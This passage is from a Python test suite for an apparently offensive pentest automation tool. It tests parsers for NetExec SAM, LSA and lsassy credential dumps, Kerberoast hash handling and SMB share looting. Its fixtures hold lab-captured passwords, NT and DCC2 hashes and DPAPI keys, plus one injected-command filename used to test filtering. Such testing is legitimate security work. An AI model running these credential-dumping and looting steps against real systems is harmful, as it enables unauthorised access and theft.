        _kernel_exploit_suggest(_les_lp, "6.8.0")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_les, _real_rc_les
    assert any(s == "info" and "less probable" in t for s, t in _les_lp["findings"]), _les_lp["findings"]

    # #41: fp_imap_pop3 construye los next-steps desde los puertos REALES (no un IMAPS:993 fijo).
    _real_gb41 = globals().get("grab_banner")
    globals()["grab_banner"] = lambda *a, **k: ""
    try:
        _ipp = fp_imap_pop3("1.2.3.4", [{"port": 995}], [{"port": 995, "name": "pop3s", "scripts": {}}], {}, False)
    finally:
        globals()["grab_banner"] = _real_gb41
    assert any("995" in n and "POP3" in n for n in _ipp["next"]), _ipp["next"]
    assert not any(":993" in n for n in _ipp["next"]), _ipp["next"]

    # #42: fp_elastic no sondea 9300 (transporte) como REST, no duplica next-steps y marca 9300 info.
    _real_hg42 = globals()["_http_get"]
    globals()["_http_get"] = lambda *a, **k: (0, {}, "")
    try:
        _el = fp_elastic("1.2.3.4", [{"port": 9200, "name": "http"}, {"port": 9300, "name": "http"}],
                         [{"port": 9200, "name": "http", "scripts": {}}], {}, False)
    finally:
        globals()["_http_get"] = _real_hg42
    assert any("transporte" in t for _s, t in _el["findings"]), _el["findings"]
    assert any("9200" in n for n in _el["next"]) and not any("9300" in n for n in _el["next"]), _el["next"]
    assert sum(1 for n in _el["next"] if "_cat/indices" in n) == 1, _el["next"]   # sin duplicar

    # #43: fp_ssh/fp_winrm interpolan el puerto detectado (ssh 2222; winrm 5986 con -S).
    _ssh43 = fp_ssh("1.2.3.4", [{"port": 2222, "name": "ssh", "scripts": {}}],
                    [{"port": 2222, "name": "ssh", "scripts": {}}], {}, False)
    assert any("ssh://1.2.3.4:2222" in n for n in _ssh43["next"]), _ssh43["next"]
    assert any(re.search(r"\bssh -p 2222 ", n) for n in _ssh43["next"]), _ssh43["next"]

    # 2.10.0 L1: fp_ssh pasa la salida ssh2-enum-algos por _ssh_algo_findings → Terrapin + ssh-audit.
    _ssh_algo_svc = [{"port": 22, "proto": "tcp", "name": "ssh", "scripts": {
        "ssh2-enum-algos": ("encryption_algorithms:\n  chacha20-poly1305@openssh.com\n  aes128-cbc\n"
                            "mac_algorithms:\n  hmac-sha1\nserver_host_key_algorithms:\n  ssh-rsa\n")}}]
    _sshL1 = fp_ssh("1.2.3.4", _ssh_algo_svc, _ssh_algo_svc, {}, False)
    assert any(_s == "media" and "Terrapin" in t for _s, t in _sshL1["findings"]), _sshL1["findings"]
    assert any("ssh-audit 1.2.3.4" in n for n in _sshL1["next"]), _sshL1["next"]

    # 2.10.0 L2/L4: fp_nfs → NIS de rpcinfo (ypserv) + ruta NFSv4 cuando showmount no da exports.
    _real_have_nfsL, _real_rc_nfsL, _real_nxc_nfsL = globals()["have"], run_capture, globals()["nxc_bin"]
    _nfs_svc = [{"port": 2049, "proto": "tcp", "name": "nfs", "scripts": {
        "rpcinfo": "   program vers proto   port  service\n    100004    2    udp    111  ypserv\n"}},
                {"port": 111, "proto": "tcp", "name": "rpcbind", "scripts": {}}]
    globals()["have"], globals()["nxc_bin"] = (lambda *_a, **_k: False), (lambda: None)
    try:
        _nfsL = fp_nfs("1.2.3.4", _nfs_svc, _nfs_svc, {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _real_have_nfsL, _real_rc_nfsL, _real_nxc_nfsL
    assert any(_s == "media" and "NIS" in t and "ypserv" in t for _s, t in _nfsL["findings"]), _nfsL["findings"]
    assert any("ypcat" in n for n in _nfsL["next"]), _nfsL["next"]            # _nis_recon_cmds (L2)
    assert any("NFSv4" in t for _s, t in _nfsL["findings"]), _nfsL["findings"]  # L4
    assert any("mount -t nfs4" in n for n in _nfsL["next"]), _nfsL["next"]

    _real_nxcbin43 = nxc_bin
    globals()["nxc_bin"] = lambda: None
    try:
        _wr43 = fp_winrm("1.2.3.4", [{"port": 5986}], [{"port": 5986, "name": "winrm"}], {}, False)
    finally:
        globals()["nxc_bin"] = _real_nxcbin43
    assert any("evil-winrm" in n and " -S" in n for n in _wr43["next"]), _wr43["next"]

    # Regresión con ruido REAL capturado contra un objetivo: el módulo SSH de nxc (bug
    # conocido de paramiko, NetExec#312) mete líneas 'ERROR Internal Paramiko error for
    # user:pass, Error reading SSH protocol banner...' sueltas entre los '[-]' normales.
    # No llevan '[+]' → deben quedar fuera sin romper el parseo de lo que SÍ hay alrededor
    # (aquí ningún '[+]' real, pero si lo hubiera entre el ruido, debe seguir saliendo).
    _ssh_noise = (
        "SSH         10.129.202.136  22     10.129.202.136   [-] chris:123456\n"
        "[13:10:54] ERROR    Internal Paramiko error for dennis:12345, Error reading SSH "
        "protocol banner[Errno 104] Connection reset by peer                       ssh.py:134\n"
        "SSH         10.129.202.136  22     10.129.202.136   [-] jerome:12345\n"
        "SSH         10.129.202.136  22     10.129.202.136   [+] john:Summer2024! (Pwn3d!)\n"
        "           ERROR    Internal Paramiko error for chris:password, Error reading SSH "
        "protocol banner[Errno 104] Connection reset by peer                       ssh.py:134\n"
    )
    _ssh_hits = _parse_nxc_bulk_successes(_ssh_noise)
    assert _ssh_hits == [{"user": "john", "password": "Summer2024!", "pwn3d": True}]   # el ruido no tapa el único [+] real ni cuela falsos positivos

    # _parse_nxc_sam / _parse_nxc_lsa: formato REAL de un volcado contra un objetivo HTB
    # (Windows standalone, cuenta local 'bob' con password reuse) — capturado en vivo.
    _sam_out = (
        "SMB         10.129.4.104    445    FRONTDESK01      [*] Windows 10 / Server 2019 Build 18362 x64 (name:FRONTDESK01) (domain:FrontDesk01) (signing:False) (SMBv1:None)\n"
        "SMB         10.129.4.104    445    FRONTDESK01      [+] FrontDesk01\\bob:HTB_@cademy_stdnt! (Pwn3d!)\n"
        "SMB         10.129.4.104    445    FRONTDESK01      [*] Dumping SAM hashes\n"
        "SMB         10.129.4.104    445    FRONTDESK01      Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
        "SMB         10.129.4.104    445    FRONTDESK01      bob:1001:aad3b435b51404eeaad3b435b51404ee:3c0e5d303ec84884ad5c3b7876a06ea6:::\n"
        "SMB         10.129.4.104    445    FRONTDESK01      [+] Added 2 SAM hashes to the database\n"
    )
    _sam_accs = _parse_nxc_sam(_sam_out)
    assert len(_sam_accs) == 2
    assert any(a["user"] == "Administrator" and a["blank"] for a in _sam_accs)   # hash NT nulo → contraseña vacía
    assert any(a["user"] == "bob" and not a["blank"] and a["nt_hash"] == "3c0e5d303ec84884ad5c3b7876a06ea6" for a in _sam_accs)
    assert _parse_nxc_sam("nada por aquí") == []

    _lsa_out = (
        "SMB         10.129.4.104    445    FRONTDESK01      [*] Windows 10 / Server 2019 Build 18362 x64 (name:FRONTDESK01) (domain:FrontDesk01) (signing:False) (SMBv1:None)\n"
        "SMB         10.129.4.104    445    FRONTDESK01      [+] FrontDesk01\\bob:HTB_@cademy_stdnt! (Pwn3d!)\n"
        "SMB         10.129.4.104    445    FRONTDESK01      [*] Dumping LSA secrets\n"
        "SMB         10.129.4.104    445    FRONTDESK01      dpapi_machinekey:0xc03a4a9b2c045e545543f3dcb9c181bb17d6bdce\n"
        "dpapi_userkey:0x50b9fa0fd79452150111357308748f7ca101944a\n"
        "SMB         10.129.4.104    445    FRONTDESK01      frontdesk:Password123\n"
        "SMB         10.129.4.104    445    FRONTDESK01      [+] Dumped 2 LSA secrets to /tmp/x.secrets and /tmp/x.cached\n"
    )
    _lsa = _parse_nxc_lsa(_lsa_out)
    assert _lsa["dpapi"] == [("dpapi_machinekey", "0xc03a4a9b2c045e545543f3dcb9c181bb17d6bdce"),
                             ("dpapi_userkey", "0x50b9fa0fd79452150111357308748f7ca101944a")]
    assert _lsa["creds"] == [("frontdesk", "Password123")]
    assert _lsa["nlkm"] == [] and _lsa["raw"] == []   # el banner/marcadores/Pwn3d! no se cuelan como "raw"
    assert _parse_nxc_lsa("nada por aquí") == {"dpapi": [], "nlkm": [], "mscache": [],
                                               "machine": [], "creds": [], "raw": ["nada por aquí"]}

    # Volcado LSA REAL de un MS01 unido a INLANEFREIGHT.LOCAL (capturado en vivo): mezcla DCC2
    # (MSCache, crackeable offline), secretos de la cuenta de máquina MS01$ (aes/des/plain/NTLM)
    # y UNA credencial en texto claro de verdad (tpetty) — el parser tiene que separarlos y
    # meter al pool SOLO la cleartext. El 'usuario' de la línea DCC2 traía un byte NUL incrustado
    # ('…LOCAL\x00/tpetty') que antes reventaba subprocess.run() y tiraba toda la fase.
    _lsa_real = (
        "SMB  172.16.6.50  445  MS01  [*] Dumping LSA secrets\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT.LOCAL\x00/tpetty:$DCC2$10240#tpetty#685decd67a67f5b6e45a182ed076d801: (2026-11-19 10:20:48)\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT.LOCAL/svc_sql:$DCC2$10240#svc_sql#acc5441d637ce6aabf3a3d9d4f8137fb: (2022-04-12 02:51:02)\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT\\MS01$:aes256-cts-hmac-sha1-96:886d75fd2914fd21a2642e40740b24297bf3a1a4363adfe6863f07adb02cd1dd\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT\\MS01$:aes128-cts-hmac-sha1-96:d809794df7f64e6f39906c92ae0d1eb5\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT\\MS01$:des-cbc-md5:d6e01a495d197546\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT\\MS01$:plain_password_hex:e30762ab6ef48f3aae39ee052184572a\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT\\MS01$:aad3b435b51404eeaad3b435b51404ee:6c7a0cb1f77a26bb871c517dd43bfab1:::\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT\\tpetty:Sup3rS3cur3D0m@inU2eR\n"
        "SMB  172.16.6.50  445  MS01  dpapi_machinekey:0x8dbe842a7352000be08ef80e32bb35609e7d1786\n"
        "dpapi_userkey:0xb20d199f3d953f7977a6363a69a9fe21d97ecd19\n"
        "SMB  172.16.6.50  445  MS01  [+] Dumped 10 LSA secrets to /home/x/.nxc/logs/lsa/MS01.secrets and MS01.cached\n"
    )
    _lr = _parse_nxc_lsa(_lsa_real)
    assert _lr["creds"] == [("INLANEFREIGHT\\tpetty", "Sup3rS3cur3D0m@inU2eR")], _lr["creds"]
    assert len(_lr["mscache"]) == 2 and all("\x00" not in u for u, _ in _lr["mscache"])   # NUL limpiado
    assert all(h.startswith("$DCC2$") for _, h in _lr["mscache"])
    assert len(_lr["machine"]) == 5                       # aes256/aes128/des/plain_hex/NTLM-SAM del MS01$
    assert all("MS01$" in ln for ln in _lr["machine"])
    assert len(_lr["dpapi"]) == 2                          # machinekey (con prefijo) + userkey (línea partida sin prefijo)
    assert _lr["raw"] == []                                # nada mal clasificado como basura
    # y lo más importante: ninguna línea DCC2/máquina se coló como credencial cleartext
    assert not any("$DCC2$" in s or "MS01$" in u or "aes" in s[:4] for u, s in _lr["creds"])

    # Secretos LSA cuya ETIQUETA lleva espacios: secretsdump (lo que nxc --lsa envuelve) emite
    # '(Unknown User):<pw>' (DefaultPassword/autologon y servicios _SC_ sin resolver) y
    # 'NT AUTHORITY\\LocalService:<pw>'. El regex viejo exigía etiqueta sin espacios → iban a
    # 'raw' (ni hallazgo ni pool). Y ASPNET se formatea 'ASPNET: <pw>' (espacio tras ':') → hay
    # que .strip() el secreto o se reutiliza una contraseña con un espacio inicial. (#bug LSA)
    _lsa_sp = (
        "SMB  10.10.10.5  445  WEB01  [*] Dumping LSA secrets\n"
        "SMB  10.10.10.5  445  WEB01  (Unknown User):DefaultP@ss1\n"
        "SMB  10.10.10.5  445  WEB01  NT AUTHORITY\\LocalService:Svc0ntheBox!\n"
        "SMB  10.10.10.5  445  WEB01  ASPNET: Asp#Secret2024\n"
        "SMB  10.10.10.5  445  WEB01  [+] Dumped 3 LSA secrets\n"
    )
    _lsp = _parse_nxc_lsa(_lsa_sp)
    assert ("(Unknown User)", "DefaultP@ss1") in _lsp["creds"], _lsp["creds"]
    assert ("NT AUTHORITY\\LocalService", "Svc0ntheBox!") in _lsp["creds"], _lsp["creds"]
    assert ("ASPNET", "Asp#Secret2024") in _lsp["creds"], _lsp["creds"]   # sin espacio inicial
    assert _lsp["raw"] == [], _lsp["raw"]

    # _parse_lsassy: formato REAL de nxc/modules/lsassy.py (print_credentials/write_tickets,
    # confirmado contra el código fuente) — una sesión con contraseña en claro (mssqlsvc) y
    # otra solo con hash (jmontgomery, LM:NT) deben separarse por 'is_hash'; sin tickets.
    _lsassy_out = (
        "SMB  172.16.6.50  445  MS01  [*] Dumping lsass with comsvcs method\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT.LOCAL\\mssqlsvc D@ta_bAse_adm1n!\n"
        "SMB  172.16.6.50  445  MS01  INLANEFREIGHT.LOCAL\\jmontgomery aad3b435b51404eeaad3b435b51404ee:7a21990fcd3d759941e45c490f143d5f\n"
        "SMB  172.16.6.50  445  MS01  No Kerberos tickets found\n"
    )
    _lcreds, _ltickets = _parse_lsassy(_lsassy_out)
    assert ("INLANEFREIGHT.LOCAL\\mssqlsvc", "D@ta_bAse_adm1n!", False) in _lcreds
    assert ("INLANEFREIGHT.LOCAL\\jmontgomery",
            "aad3b435b51404eeaad3b435b51404ee:7a21990fcd3d759941e45c490f143d5f", True) in _lcreds
    assert _ltickets is None
    assert _parse_lsassy("SMB 10.0.0.1 445 H No credentials found\n") == ([], None)
    assert _parse_lsassy("") == ([], None)
    _, _ltk = _parse_lsassy("SMB  172.16.6.50  445  MS01  Saved 2 Kerberos ticket(s) to /home/op/.nxc/modules/lsassy\n")
    assert _ltk == (2, "/home/op/.nxc/modules/lsassy")

    # Regresión REAL (operador real, pass-the-hash de Administrator tras backup_operator→DCSync):
    # el banner de conexión/login de nxc ('[+] dominio\\user:hash (Pwn3d!)', SIEMPRE impreso antes
    # de la salida del propio módulo) NO debe colarse como una credencial de lsassy — antes
    # 'Administrator:HASH' se leía como 'usuario' y '(Pwn3d!)' como 'secreto', y esa basura
    # terminaba en el pool de reutilización, creciendo cada ronda con un STATUS_LOGON_FAILURE más
    # (visto en vivo: Quick Wins se llenó de docenas de duplicados con el mismo patrón).
    _bo_lsassy_out = (
        "SMB  10.0.0.1  445  DC01  [+] SOUPEDECODE.LOCAL\\Administrator:8982babd4da89d33210779a6c5b078bd (Pwn3d!)\n"
        "SMB  10.0.0.1  445  DC01  [*] Dumping lsass with comsvcs method\n"
        "SMB  10.0.0.1  445  DC01  No credentials found\n"
    )
    assert _parse_lsassy(_bo_lsassy_out) == ([], None), _parse_lsassy(_bo_lsassy_out)
    # Un banner de FALLO (credencial garbage ya corrompida, reprobada por _reuse_chain) tampoco
    # debe colarse — mismo patrón, con '[-] ... STATUS_LOGON_FAILURE' en vez de '[+] ... (Pwn3d!)'.
    _bo_fail_out = "SMB  10.0.0.1  445  DC01  [-] SOUPEDECODE.LOCAL\\Administrator:8982babd...:(Pwn3d!) STATUS_LOGON_FAILURE\n"
    assert _parse_lsassy(_bo_fail_out) == ([], None), _parse_lsassy(_bo_fail_out)
    # Pero una credencial REAL de lsassy (sin marcador de nxc delante) sigue colando con
    # normalidad — el fix no debe volverse tan agresivo que descarte hallazgos genuinos.
    _bo_real_cred = "SMB  10.0.0.1  445  DC01  SOUPEDECODE.LOCAL\\svc_backup Sup3rS3cr3t!\n"
    assert _parse_lsassy(_bo_real_cred) == ([("SOUPEDECODE.LOCAL\\svc_backup", "Sup3rS3cr3t!", False)], None)

    # Mismo bug, mismo fix, en _parse_nxc_lsa (--lsa): un banner con marcador de nxc no debe
    # colarse como credencial 'creds' aunque tenga forma 'algo:algo'.
    _lsa_banner_out = "SMB  10.0.0.1  445  DC01  [-] SOUPEDECODE.LOCAL\\Administrator:garbage STATUS_LOGON_FAILURE\n"
    assert _parse_nxc_lsa(_lsa_banner_out)["creds"] == []

    # _parse_iis_appcmd: formato real de nxc/modules/iis.py (execute_appcmd) — credencial en
    # claro, cuenta sin contraseña, y los banners de éxito/fallo del propio nxc (que SÍ llevan
    # '[...]', a diferencia de la línea real del módulo) no deben colarse como credencial.
    _iis_out = (
        "SMB  10.0.0.1  445  DC01  [*] Checking For Hidden Credentials With Appcmd.exe\n"
        "SMB  10.0.0.1  445  DC01  [+] Credentials Found for APPPOOL: DefaultAppPool\n"
        "SMB  10.0.0.1  445  DC01  Username: IIS_AppPoolUser, Password: AppP0ol_S3cret!\n"
        "SMB  10.0.0.1  445  DC01  [+] Credentials Found for APPPOOL: ClassicAppPool\n"
        "SMB  10.0.0.1  445  DC01  Username: svc_iis - User Does Not Have A Password\n"
    )
    assert _parse_iis_appcmd(_iis_out) == [
        ("IIS_AppPoolUser", "AppP0ol_S3cret!"), ("svc_iis", "")]
    assert _parse_iis_appcmd("SMB  10.0.0.1  445  DC01  [-] No credentials found :(\n") == []
    assert _parse_iis_appcmd("SMB  10.0.0.1  445  DC01  [-] appcmd.exe not found, this module is not applicable - x\n") == []
    assert _parse_iis_appcmd("") == []

    # roasting (nxc --asreproast/--kerberoasting) y spider de contenido: parsers puros (sin red)
    assert _count_roast("$krb5asrep$23$u@DOM:abc\n$krb5tgs$23$*svc$DOM$def") == 2
    assert _count_roast("sin hashes") == 0

    # Regresión #G1: GetUserSPNs/GetNPUsers con '-outputfile' vuelcan los hashes SOLO al fichero
    # (impacket 0.13.1, GetUserSPNs.py: 'if fd is None: print(entry) else: fd.write(entry)') —
    # stdout nunca los trae, así que contar sobre 'out' (_count_roast) siempre daba 0 aunque el
    # fichero sí tuviera botín de verdad. _count_roast_file lee el fichero de verdad.
    with tempfile.TemporaryDirectory() as _cr_d:
        _cr_f = Path(_cr_d) / "kerb.txt"
        _cr_f.write_text("$krb5tgs$23$*svc_sql$DOM$cifs~hash\n$krb5tgs$23$*svc_http$DOM$http~hash\n")
        assert _count_roast_file(str(_cr_f)) == 2
    assert _count_roast_file("/no/existe/kerb.txt") == 0   # el comando falló antes de escribir nada
    assert _file_sig("/no/existe/kerb.txt") is None
    # _hashcat_roast_modes: etype del hash → modo hashcat REAL (una cuenta AES-only NO crackea con 13100).
    assert _hashcat_roast_modes("$krb5tgs$23$*svc$DOM$x") == ["13100"]      # TGS RC4
    assert _hashcat_roast_modes("$krb5tgs$18$*svc$DOM$x") == ["19700"]      # TGS AES256
    assert _hashcat_roast_modes("$krb5tgs$17$*svc$DOM$x") == ["19600"]      # TGS AES128
    assert _hashcat_roast_modes("$krb5asrep$23$u@DOM:x") == ["18200"]       # AS-REP RC4
    assert _hashcat_roast_modes("$krb5asrep$18$u@DOM:x") == ["32200"]       # AS-REP AES256
    # dump MIXTO (RC4 + AES) → lista ambos modos, en orden de aparición, sin repetir
    assert _hashcat_roast_modes("$krb5tgs$23$a\n$krb5tgs$18$b\n$krb5tgs$23$c") == ["13100", "19700"]
    assert _hashcat_roast_modes("sin hashes") == [] and _hashcat_roast_modes("") == []
    assert _roast_hashcat_hint(["19700"]) == " (hashcat -m 19700)" and _roast_hashcat_hint([]) == ""
    assert _roast_hashcat_hint(["13100", "19700"]) == " (hashcat -m 13100/19700)"
    with tempfile.TemporaryDirectory() as _hm_d:
        _hm_f = Path(_hm_d) / "kerb.txt"
        _hm_f.write_text("$krb5tgs$18$*svc$DOM$aeshash\n")
        assert _hashcat_roast_modes_file(str(_hm_f)) == ["19700"]
    assert _hashcat_roast_modes_file("/no/existe/kerb.txt") == []
    _spider_out = ("SMB 10.0.0.1 445 DC [*] Started spidering\n"
                   "//Finance/budget.xlsx [lastm:'2024-01-01 10:00' size:1024]\n"
                   "//Finance/creds.txt [lastm:'2024-02-02 11:00' size:64]\n"
                   "SMB 10.0.0.1 445 DC [*] Done spidering (Completed in 1s)")
    assert _parse_spider_hits(_spider_out) == ["//Finance/budget.xlsx", "//Finance/creds.txt"]
    assert _parse_spider_hits("[*] Started spidering\nSMB 10.0.0.1 445 DC [+] DC\\user:") == []  # banner/estado no cuela
    # #31: separa señal real de FP crónicos (logs de instalador/SO donde el regex casa con la prosa).
    _sp_sig, _sp_fp = _split_spider_hits([
        "//Users/Administrator/AppData/Local/Temp/ASPNETSetup_00000.log",
        "//Users/Administrator/AppData/Local/dd_vcredistMSI471F.txt",
        "//Finance/creds.txt", "//web/web.config", "//IT/unattend.xml"])
    assert _sp_sig == ["//Finance/creds.txt", "//web/web.config", "//IT/unattend.xml"]   # señal real intacta
    assert len(_sp_fp) == 2 and all("log" in h.lower() or "vcredist" in h.lower() for h in _sp_fp)
    assert _split_spider_hits([]) == ([], [])
    # un .log que NO es de instalador conocido NO se trata como FP (mejor un falso 'alta' que perder un secreto)
    assert _split_spider_hits(["//share/app/debug.log"]) == (["//share/app/debug.log"], [])
    # _spider_hit_relpath: el hit del spider es una UNC '//share/dir/f'; nxc --get-file necesita la
    # ruta RELATIVA al share (--share ya da el share), o falla con STATUS_OBJECT_PATH_NOT_FOUND
    # (operador, run real HTB Authority). Quita el prefijo del share y pasa a separadores '\'.
    assert _spider_hit_relpath("//Development/Automation/Ansible/ADCS/tox.ini", "Development") == "Automation\\Ansible\\ADCS\\tox.ini"
    assert _spider_hit_relpath("//Finance/creds.txt", "Finance") == "creds.txt"
    # si el 1er componente no coincide literalmente con --share, se quita igual (nxc imprime el share en la UNC)
    assert _spider_hit_relpath("//Finance/sub/f.txt", "OtroShare") == "sub\\f.txt"

    # --- --loot: descarga (solo lectura) + grep LOCAL del CONTENIDO de los shares legibles ------
    # _smb_recurse_files: del 'recurse ON; ls' saca (ruta_rel_al_share, tamaño) de CADA fichero,
    # saltando '.'/'..' y directorios y prefijando el subdirectorio del recorrido (líneas '\dir').
    _ls = ("\\\n"
           "  readme.txt                          A       10  Mon Jan  1 00:00:00 2024\n"
           "\\Ansible\n"
           "  .                                   D        0  Mon Jan  1 00:00:00 2024\n"
           "  ..                                  D        0  Mon Jan  1 00:00:00 2024\n"
           "  vault.yml                           A      500  Mon Jan  1 00:00:00 2024\n")
    _rf = _smb_recurse_files(_ls)
    assert ("readme.txt", 10) in _rf and ("Ansible\\vault.yml", 500) in _rf and len(_rf) == 2
    # _loot_eligible: tamaño en (0, cap], sin traversía '..' y SIN ruido de logs de instalador.
    _elig, _big, _fpn, _fpq = _loot_eligible(
        [("ok.txt", 100), ("big.bin", 10 ** 9), ("Windows\\Logs\\CBS\\CBS.log", 50),
         ("Temp\\dd_vcredist_amd64.log", 20), ("..\\escape.txt", 10)], 2 * 1024 * 1024)
    assert _elig == [("ok.txt", 100)] and _big == 1 and _fpn == 2 and _fpq == 0
    # Fix: un nombre con comilla doble rompería el -c de smbclient (get "rel" "local") — se descarta.
    _elig_q, _, _, _sq = _loot_eligible([("a\"b.txt", 100), ("ok2.txt", 100)], 1024 * 1024)
    assert _sq == 1 and [r for r, _ in _elig_q] == ["ok2.txt"], (_elig_q, _sq)
    # Regresión (auditoría SMB 1.2): smbclient trocea '-c' por ';' SIN respetar comillas, así
    # que un fichero remoto 'a;rm x.txt;b.txt' haría que el 'get' ejecutara 'rm x.txt' en el
    # share (el nombre lo pone el objetivo). Se descarta igual que la comilla y los de control.
    _elig_s, _, _, _ss = _loot_eligible([("a;rm x.txt;b.txt", 10), ("dir\\n\x07.txt", 10), ("ok3.txt", 10)], 1024 * 1024)
    assert _ss == 2 and [r for r, _ in _elig_s] == ["ok3.txt"], (_elig_s, _ss)
    assert _smbclient_unsafe_name('x;y') and _smbclient_unsafe_name('x"y') and _smbclient_unsafe_name("x\ny")
    assert not _smbclient_unsafe_name("Dept Shares\\IT\\web.config") and not _smbclient_unsafe_name("año (1).txt")
    # Regresión (auditoría SMB 1.1): 800 'get' de ruta larga en UN solo '-c' superan el límite de
    # 128 KiB por argumento de Linux → OSError E2BIG que tumbaba todo el footprint SMB. Se parte
    # en lotes holgados, sin perder ni reordenar ninguno; y run_capture ya no propaga OSError.
    _gets = [f'get "Policies\\{{{i:08d}-AAAA-BBBB-CCCC-DDDDDDDDDDDD}}\\Machine\\Preferences\\Groups\\Groups.xml" "/tmp/loot/SYSVOL/{i}/Groups.xml"' * 2
             for i in range(800)]
    _gb = _smbclient_get_batches(_gets)
    assert len(_gb) > 1 and [g for b in _gb for g in b] == _gets, len(_gb)
    assert all(len(("prompt OFF; " + "; ".join(b)).encode()) < 100000 for b in _gb), [len("; ".join(b)) for b in _gb]
    assert _smbclient_get_batches([]) == [] and _smbclient_get_batches(["get a b"]) == [["get a b"]]
    _rc_big, _out_big = run_capture(["true", "x" * 200000], timeout=5, quiet=True)
    assert _rc_big is None and _out_big == "", (_rc_big, _out_big)
    # _loot_grep: exige un VALOR tras la palabra sensible (pocos FP) y ETIQUETA cada coincidencia.
    _graw = _loot_grep("password: Welcome123!\n"
                       "# acuerdate de cambiar tu password mas tarde\n"      # prosa sin valor → NO cuenta
                       "-----BEGIN OPENSSH PRIVATE KEY-----\n"
                       "$ANSIBLE_VAULT;1.1;AES256\n"
                       "aws_access_key_id = AKIAIOSFODNN7EXAMPLE\n")
    _lbls = {lbl for lbl, _ in _graw}
    assert {"clave privada", "vault Ansible", "asignación de secreto", "AWS key"} <= _lbls
    assert not any("mas tarde" in v for _, v in _graw)       # la prosa sin '=/:'+valor NO es secreto
    # _is_probably_binary: un NUL (o demasiado byte no-texto) → binario (no greparlo como texto).
    assert _is_probably_binary(b"MZ\x00\x00\x90") is True
    assert _is_probably_binary(b"hola mundo\n") is False and _is_probably_binary(b"") is False
    # _smbclient_auth: anónimo / usuario+pass / dominio / hash NTLM (--pw-nt-hash, solo la parte NT).
    assert _smbclient_auth("") == ["-N"]
    assert _smbclient_auth("guest") == ["-U", "guest%"]
    assert _smbclient_auth("svc", "P@ss") == ["-U", "svc%P@ss"]
    assert _smbclient_auth("svc", "P@ss", domain="CORP") == ["-U", "CORP\\svc%P@ss"]
    assert _smbclient_auth("adm", "aad3b435b51404eeaad3b435b51404ee:" + "de" * 16, is_hash=True) \
        == ["-U", "adm%" + "de" * 16, "--pw-nt-hash"]
    # _smbclient_auth use_krb=True: mismo '-U user%pass', con '-k' añadido (NTLM restringido en el
    # DC, ver _kerberos_fallback — sin esto el looteo fallaba en silencio, "0 ficheros" en vez de error).
    assert _smbclient_auth("svc", "P@ss", use_krb=True) == ["-U", "svc%P@ss", "-k"]
    assert _smbclient_auth("adm", "aad3b435b51404eeaad3b435b51404ee:" + "de" * 16, is_hash=True, use_krb=True) \
        == ["-U", "adm%" + "de" * 16, "--pw-nt-hash", "-k"]
    # _loot_share con smb_target (use_krb=True, ver _creds_enum): el UNC usa el HOSTNAME, no la
    # IP (smbclient REAL necesita el hostname para el SPN 'cifs/host' — con la IP da
    # NT_STATUS_NOT_SUPPORTED, operator-reported en vivo contra HTB Voleur), y se añade '-I ip'
    # para que la conexión TCP siga yendo por la IP (no depende de que el hostname resuelva).
    _loot_cmds, _real_have_loot, _real_rc_loot = [], globals()["have"], run_capture
    globals()["have"] = lambda *_a, **_k: True
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_loot_cmds.append(cmd), (0, ""))[1]
    try:
        _loot_share(_fp("loot-test", "x", [445]), "10.129.232.130", "IT",
                    ["-U", "ryan.naylor%HollowOct31Nyt", "-k"], None,
                    cred_label="ryan.naylor", smb_target="dc.voleur.htb")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_loot, _real_rc_loot
    assert _loot_cmds[0][:2] == ["smbclient", "//dc.voleur.htb/IT"]
    assert "-I" in _loot_cmds[0] and _loot_cmds[0][_loot_cmds[0].index("-I") + 1] == "10.129.232.130"
    # sin smb_target (comportamiento de siempre, NTLM o sin dc_host conocido): target = ip, sin '-I'.
    _loot_cmds.clear()
    globals()["have"] = lambda *_a, **_k: True
    globals()["run_capture"] = lambda cmd, timeout=None, **kw: (_loot_cmds.append(cmd), (0, ""))[1]
    try:
        _loot_share(_fp("loot-test", "x", [445]), "10.129.232.130", "IT",
                    ["-U", "ryan.naylor%HollowOct31Nyt"], None, cred_label="ryan.naylor")
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_loot, _real_rc_loot
    assert _loot_cmds[0][:2] == ["smbclient", "//10.129.232.130/IT"] and "-I" not in _loot_cmds[0]
    # Regresión (auditoría SMB 1.3): smbclient imprime también los atributos V d t s r c o n e
    # (Samba util.c, attr_strs); 'n' (no indexado) y 'c' (comprimido) son habituales en Windows y
    # antes se pegaban al nombre ('passwords.txt   An') → get con nombre falso. Dir 'Dn' = directorio.
    _ls_attr = ("\\\n"
                "  passwords.txt                       An      120  Mon Jan  1 00:00:00 2024\n"
                "  web.config                          Ac      300  Mon Jan  1 00:00:00 2024\n"
                "  Docs                                Dn        0  Mon Jan  1 00:00:00 2024\n"
                "  my notes.txt                        Hn       55  Mon Jan  1 00:00:00 2024\n")
    assert _smb_recurse_files(_ls_attr) == [("passwords.txt", 120), ("web.config", 300), ("my notes.txt", 55)], _smb_recurse_files(_ls_attr)
    assert _interesting_files(_ls_attr) == ["passwords.txt", "web.config"], _interesting_files(_ls_attr)
    # Regresión (auditoría SMB 1.8): _nxc_has_data recibe la salida CRUDA (con el log INFO de nxc
    # --verbose, que no empieza por '[') y daba siempre True → la compuerta de _smb_ad_enum no cerraba.
    _nxc_raw_denied = ("[18:53:42] INFO     Socket info: host=1.2.3.4, hostname=1.2.3.4, kerberos=False"
                       "                  connection.py:174\n"
                       "           INFO     Creating SMBv1 connection to 1.2.3.4                    smb.py:555\n"
                       "SMB  1.2.3.4  445  DC  [+] dom\\: \n"
                       "SMB  1.2.3.4  445  DC  [-] Error enumerating domain users: STATUS_ACCESS_DENIED\n")
    assert _nxc_has_data(_nxc_raw_denied) is False
